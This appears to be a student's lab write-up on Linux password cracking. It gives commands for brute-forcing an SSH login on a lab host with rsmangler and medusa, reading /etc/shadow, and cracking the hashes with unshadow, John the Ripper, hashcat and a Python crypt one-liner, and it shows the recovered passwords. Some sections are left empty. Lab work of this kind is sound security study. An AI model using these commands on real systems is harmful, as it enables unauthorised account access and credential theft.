## Introduction

For this lab passwords were cracked by utilizing the /etc/shadow and /etc/passwd and cracking the hashes using several tools such as John the Ripper, hashcat, and even some simple python. 

- [How to Grab Password Hashes]()
- [The Shadow File]()
- [Unshadow]()
- [John the Ripper Password Cracking]()
- [Hashcat Password Cracking]()

## Pre lab work

Before doing any type of password cracking I needed to ssh password for `jim.hoag` as he was apart of the wheel group which meant he had higher privileges compared to all the other uses. So I quickly guessed the ssh password. I used the word `Maine` as the base then used rsmangler to generate possible passwords. Finally medusa was used and successfully found the password.


```
rsmangler --file jim-ssh-passwords.txt -x 12 -m 9 --perms --double --reverse --swap > jim-ssh-mangled-passwords.txt
medusa -h 10.0.5.20 -u jim.hoag -P jim-ssh-mangled-passwords.txt -M ssh  
```

![jim-ssh](https://user-images.githubusercontent.com/61421800/136574529-9c65007a-8fdc-4d8f-a8e6-ec311c28f156.PNG)


## How to Grab Password Hashes

The password hashes are stored in the file `/etc/shadow`. After getting root access to a system it is very easy to read these files. 

![1](https://user-images.githubusercontent.com/61421800/136575032-2bf0e987-73ef-4ddf-a196-286a820b3d1d.PNG)

## The Shadow File
The shadow file 

## Unshadow

```
unshadow 3userpasswd.txt 3usershadow.txt > unshadowed.txt
```
![unshadow command](https://user-images.githubusercontent.com/61421800/136579781-273e43f2-bcd4-4757-bc18-299c468c0f04.PNG)

## John the Ripper Password Cracking

```
john unshadowed.txt -wordlist:/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt 
```

![donna-password-found](https://user-images.githubusercontent.com/61421800/136588549-c0ab0f10-5812-420e-90c2-cc25f9d30699.PNG)

After john the ripper cracks a password
```
john unshadowed.txt --show   
```

![4](https://user-images.githubusercontent.com/61421800/136589494-3848cfc6-d8df-494f-8844-cbfe2203e056.PNG)



## using python 
```
cat unshadowed.txt | grep frank  
python -c 'import crypt; print crypt.crypt("liverpool1","$6$xQjSkN3O")'    
```
![5](https://user-images.githubusercontent.com/61421800/136589481-07e7d042-8fe4-453b-858e-94cdc75e28b3.PNG)


## Hashcat Password Cracking

Hashcat is another tool for cracking hashes. It is much faster compared to john the ripper as even running through the entire rockyou.txt file it only took 4 minutes in total. 

the following hash cat was used 
```
hashcat -m 1800 -a 0 -o cracked.txt 3usershadow.txt /usr/share/wordlists/rockyou.txt 
```
Then the following output is displayed. After hashcat is finished it will store all  the cracked hashes in the file called `cracked.txt` As shown it found the password hashes for `liverpool1` and `billybob`
![6](https://user-images.githubusercontent.com/61421800/136591275-8c3b17de-eac3-45af-aa1c-5d0e28135ead.PNG)

## Reflection 


